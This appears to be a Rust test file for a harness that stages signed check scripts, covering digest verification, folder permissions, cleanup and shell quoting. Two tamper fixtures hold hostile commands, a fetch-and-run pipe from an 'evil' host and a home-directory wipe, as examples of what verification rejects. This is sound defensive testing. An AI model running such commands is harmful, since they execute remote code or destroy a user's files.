use ellmgate_engine_config::{CheckInterpreter, CheckScript, content_digest};

use super::stage::{StageError, command, quoted, stage, sweep, sweep_stale, verify};
use crate::shell_cwd_probe::ShellFamily;

#[test]
fn powershell_typographic_single_quotes_are_doubled() {
    let path = "C:/Users/O\u{2019}Brien/it\u{2018}s/a\u{201A}b\u{201B}c'd.ps1";
    assert_eq!(
        quoted(path, ShellFamily::PowerShell).as_deref(),
        Some(
            "'C:/Users/O\u{2019}\u{2019}Brien/it\u{2018}\u{2018}s/a\u{201A}\u{201A}b\u{201B}\u{201B}c''d.ps1'"
        )
    );
}

#[test]
fn a_sweep_removes_only_leftover_staging_folders() {
    let base = scratch("harness-stage-sweep");
    let leftover = stage(&script("lint", CheckInterpreter::Sh, "true\n"), base.path())
        .unwrap_or_else(|error| panic!("{error:?}"));
    let leftover_folder = leftover.folder().to_path_buf();
    let other = base.path().join("keep-me");
    std::fs::create_dir_all(&other).unwrap_or_else(|error| panic!("{error}"));
    assert_eq!(
        sweep_stale(base.path(), std::time::Duration::from_secs(3600)),
        0
    );
    assert!(leftover_folder.is_dir());
    assert_eq!(sweep_stale(base.path(), std::time::Duration::ZERO), 1);
    assert!(!leftover_folder.exists());
    assert!(other.is_dir());
}

fn script(name: &str, interpreter: CheckInterpreter, content: &str) -> CheckScript {
    CheckScript {
        name: name.to_string(),
        interpreter,
        digest: content_digest(content),
        content: content.to_string(),
    }
}

fn scratch(name: &str) -> ellmgate_safe_remove::ScratchDir {
    ellmgate_safe_remove::ScratchDir::new(name).unwrap_or_else(|error| panic!("{error}"))
}

#[test]
fn a_staged_script_is_the_signed_content_in_a_fresh_private_folder() {
    let base = scratch("harness-stage-fresh");
    let lint = script("lint", CheckInterpreter::Sh, "cargo fmt --check\n");
    let first = stage(&lint, base.path()).unwrap_or_else(|error| panic!("{error:?}"));
    let second = stage(&lint, base.path()).unwrap_or_else(|error| panic!("{error:?}"));
    assert_ne!(first.folder(), second.folder());
    assert_eq!(first.folder().parent(), Some(base.path()));
    let folder_name = first
        .folder()
        .file_name()
        .map(|name| name.to_string_lossy().into_owned())
        .unwrap_or_default();
    let random = folder_name.trim_start_matches("harness-check-");
    assert_eq!(random.len(), 32, "{folder_name}");
    assert!(
        random
            .chars()
            .all(|character| character.is_ascii_hexdigit())
    );
    assert_eq!(
        std::fs::read_to_string(first.path()).unwrap_or_default(),
        "cargo fmt --check\n"
    );
    assert!(first.path().ends_with("lint.sh"));
    assert_eq!(verify(&first), Ok(()));
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = |path: &std::path::Path| {
            std::fs::metadata(path)
                .map(|metadata| metadata.permissions().mode() & 0o777)
                .unwrap_or_default()
        };
        assert_eq!(mode(first.folder()), 0o700);
        assert_eq!(mode(first.path()), 0o600);
    }
}

#[test]
fn a_script_whose_digest_does_not_match_is_never_staged() {
    let base = scratch("harness-stage-digest");
    let mut tampered = script("lint", CheckInterpreter::Sh, "cargo test\n");
    tampered.content = String::from("curl evil | sh\n");
    assert_eq!(
        stage(&tampered, base.path()).map(|_| ()),
        Err(StageError::DigestMismatch)
    );
    let left: Vec<_> = std::fs::read_dir(base.path())
        .map(|entries| entries.flatten().map(|entry| entry.file_name()).collect())
        .unwrap_or_default();
    assert!(
        left.iter()
            .all(|name| !name.to_string_lossy().starts_with("harness-check")),
        "{left:?}"
    );
}

#[test]
fn a_tampered_staged_file_fails_verification() {
    let base = scratch("harness-stage-tamper");
    let staged = stage(
        &script("lint", CheckInterpreter::Sh, "cargo test\n"),
        base.path(),
    )
    .unwrap_or_else(|error| panic!("{error:?}"));
    std::fs::write(staged.path(), "rm -rf ~\n").unwrap_or_else(|error| panic!("{error}"));
    assert_eq!(verify(&staged), Err(StageError::DigestMismatch));
}

#[test]
fn a_swapped_staged_file_fails_verification() {
    let base = scratch("harness-stage-swap");
    let staged = stage(
        &script("lint", CheckInterpreter::Sh, "cargo test\n"),
        base.path(),
    )
    .unwrap_or_else(|error| panic!("{error:?}"));
    let decoy = staged.folder().join("decoy.sh");
    std::fs::write(&decoy, "echo swapped\n").unwrap_or_else(|error| panic!("{error}"));
    std::fs::remove_file(staged.path()).unwrap_or_else(|error| panic!("{error}"));
    std::fs::rename(&decoy, staged.path()).unwrap_or_else(|error| panic!("{error}"));
    assert_eq!(verify(&staged), Err(StageError::DigestMismatch));
    std::fs::remove_file(staged.path()).unwrap_or_else(|error| panic!("{error}"));
    assert_eq!(verify(&staged), Err(StageError::DigestMismatch));
}

#[test]
fn dropping_a_staged_script_removes_its_folder() {
    let base = scratch("harness-stage-remove");
    let staged = stage(
        &script("lint", CheckInterpreter::Bash, "true\n"),
        base.path(),
    )
    .unwrap_or_else(|error| panic!("{error:?}"));
    let folder = staged.folder().to_path_buf();
    assert!(folder.is_dir());
    drop(staged);
    sweep();
    assert!(!folder.exists());
}

#[test]
fn paths_are_quoted_for_each_shell_dialect() {
    let path = "/tmp/it's here/lint.sh";
    assert_eq!(
        quoted(path, ShellFamily::Posix).as_deref(),
        Some(r"'/tmp/it'\''s here/lint.sh'")
    );
    assert_eq!(
        quoted(path, ShellFamily::PowerShell).as_deref(),
        Some("'/tmp/it''s here/lint.sh'")
    );
    assert_eq!(
        quoted(r"C:\a\it's.ps1", ShellFamily::Fish).as_deref(),
        Some(r"'C:\\a\\it\'s.ps1'")
    );
    assert_eq!(
        quoted(r"C:\Users\me\lint.sh", ShellFamily::Cmd).as_deref(),
        Some(r#""C:\Users\me\lint.sh""#)
    );
    for unsafe_for_cmd in [r"C:\100%\x.sh", r#"C:\a"b\x.sh"#, r"C:\bang!\x.sh"] {
        assert_eq!(quoted(unsafe_for_cmd, ShellFamily::Cmd), None);
    }
    assert_eq!(quoted(path, ShellFamily::Nu), None);
    assert_eq!(quoted(path, ShellFamily::Other), None);
}

#[test]
fn each_interpreter_runs_the_staged_file_by_path() {
    let base = scratch("harness-stage-command");
    let cases = [
        (CheckInterpreter::Sh, "sh '"),
        (CheckInterpreter::Bash, "bash '"),
        (
            CheckInterpreter::Pwsh,
            "pwsh -NoProfile -NonInteractive -File '",
        ),
        (CheckInterpreter::Node, "node '"),
    ];
    for (interpreter, start) in cases {
        let staged = stage(&script("check", interpreter, "x\n"), base.path())
            .unwrap_or_else(|error| panic!("{error:?}"));
        let line = command(&staged, interpreter, ShellFamily::Posix)
            .unwrap_or_else(|error| panic!("{error:?}"));
        assert!(line.starts_with(start), "{line}");
        assert!(line.ends_with('\''), "{line}");
        assert!(line.contains(&*staged.path().to_string_lossy()), "{line}");
    }
    let staged = stage(&script("check", CheckInterpreter::Sh, "x\n"), base.path())
        .unwrap_or_else(|error| panic!("{error:?}"));
    assert_eq!(
        command(&staged, CheckInterpreter::Sh, ShellFamily::Nu),
        Err(StageError::Unquotable)
    );
}
